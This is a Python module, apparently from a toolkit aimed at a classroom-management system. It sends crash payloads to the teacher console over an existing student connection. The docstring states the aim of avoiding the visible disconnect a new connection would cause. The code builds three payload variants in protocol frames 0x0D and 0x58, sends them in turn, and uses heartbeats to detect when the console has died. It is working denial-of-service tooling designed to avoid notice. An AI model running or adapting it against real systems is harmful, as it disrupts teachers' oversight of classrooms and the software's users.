# -*- coding: utf-8 -*-
"""经「已建立的学生会话」投递崩溃载荷（不新建连接）。

参考实现是「新建 TCP 连接 → 立刻写裸路径串」。教师端按「对端 IP:0」登记会话，同 IP
再来一条连接会先向旧会话发告别帧再处理新的（docs/analysis/scan-drop-rootcause.md
§2.5–2.6）——于是发送方那台学生在教师端屏幕上显示掉线。

如果同一条路径能走**已建立连接上的合法帧**，就不产生新连接，也不用换源地址。本模块只做
「造变体 + 在给定客户端上依次投递 + 用心跳判活」，不建连接、不选源地址（那两件事分别在
`features/proto9003/student.py` 与 `features/crash/source.py`）。

三个变体的差别只是把同一轮载荷塞进不同字段：

======================  ====  ===================================
变体                    帧    塞进哪里
======================  ====  ===================================
remote（hex 文本）      0x0D  远程命令的 Path 字段
path（hex 文本）        0x58  路径请求的路径
remote-raw（原样路径）  0x0D  远程命令的 Path 字段（不解十六进制）
======================  ====  ===================================

判活用**心跳**而不是「再连一次」：后者本身就是一条新连接，会用同一个 IP 把被测会话踢掉，
把结论搅乱（这正是这个功能要绕开的行为）。
"""
from __future__ import annotations

import time

from oseasy_toolkit.core import protocol as P

#: (展示名, 变体 key)
VARIANTS = (
    ("0x0D 远程命令 · Path=十六进制文本", "remote"),
    ("0x58 路径请求 · 十六进制文本", "path"),
    ("0x0D 远程命令 · Path=原样路径", "remote-raw"),
)


def build_variant(round_data, kind):
    """把一轮载荷造成 (cmd, f1, f2, f3, payload)。"""
    hex_text = round_data["hex_text"]
    raw = round_data["path"]
    if kind == "remote":
        return 0x0D, 0, 0, None, P.remote_command_payload(path=hex_text, para="")
    if kind == "path":
        return 0x58, 0, 0, None, P.path_request_payload(hex_text)
    if kind == "remote-raw":
        return 0x0D, 0, 0, None, P.remote_command_payload(path=raw, para="")
    raise ValueError("未知变体：%r" % (kind,))


def describe(round_data):
    """给界面/命令行看的清单（不发送）。"""
    out = []
    for name, kind in VARIANTS:
        cmd, f1, f2, f3, payload = build_variant(round_data, kind)
        out.append({"name": name, "kind": kind, "cmd": cmd,
                    "bytes": len(payload), "preview": payload[:60]})
    return out


class SessionSender(object):
    """在一台已连接的客户端上按变体投递，用回调里记录的「最后一帧时刻」判活。

    frames: 无参可调用，返回最近一次收到教师端帧的 time.time()（没收到过返回 0）
    """

    def __init__(self, client, frames, wait=3.0, on_event=None):
        self.client = client
        self.frames = frames or (lambda: 0.0)
        self.wait = max(0.5, float(wait))
        self.on_event = on_event or (lambda kind, data: None)

    def _alive_since(self, since):
        """since 之后是否还收到过教师端的帧。"""
        deadline = time.time() + self.wait
        while time.time() < deadline:
            if self.frames() >= since:
                return True
            time.sleep(0.05)
        return False

    def send_one(self, round_data, kind):
        """投一个变体，返回 {alive, sent, waited}。发送失败也按「已断」回报。"""
        cmd, f1, f2, f3, payload = build_variant(round_data, kind)
        sent_at = time.time()
        try:
            self.client.send(cmd, f1, f2, f3, payload)
        except Exception as exc:
            self.on_event("log", ("发送失败：%s" % exc, "err"))
            return {"kind": kind, "alive": False, "sent": len(payload), "error": str(exc)}
        alive = self._alive_since(sent_at)
        return {"kind": kind, "alive": alive, "sent": len(payload), "waited": self.wait}

    def run(self, round_data, stop_on_dead=True):
        """依次投递；默认一旦发现对端不再回帧就停（结论已经出来了，别继续打）。"""
        results = []
        for name, kind in VARIANTS:
            res = self.send_one(round_data, kind)
            res["name"] = name
            results.append(res)
            self.on_event("variant", res)
            if stop_on_dead and not res.get("alive"):
                break
        return results


__all__ = ["VARIANTS", "build_variant", "describe", "SessionSender"]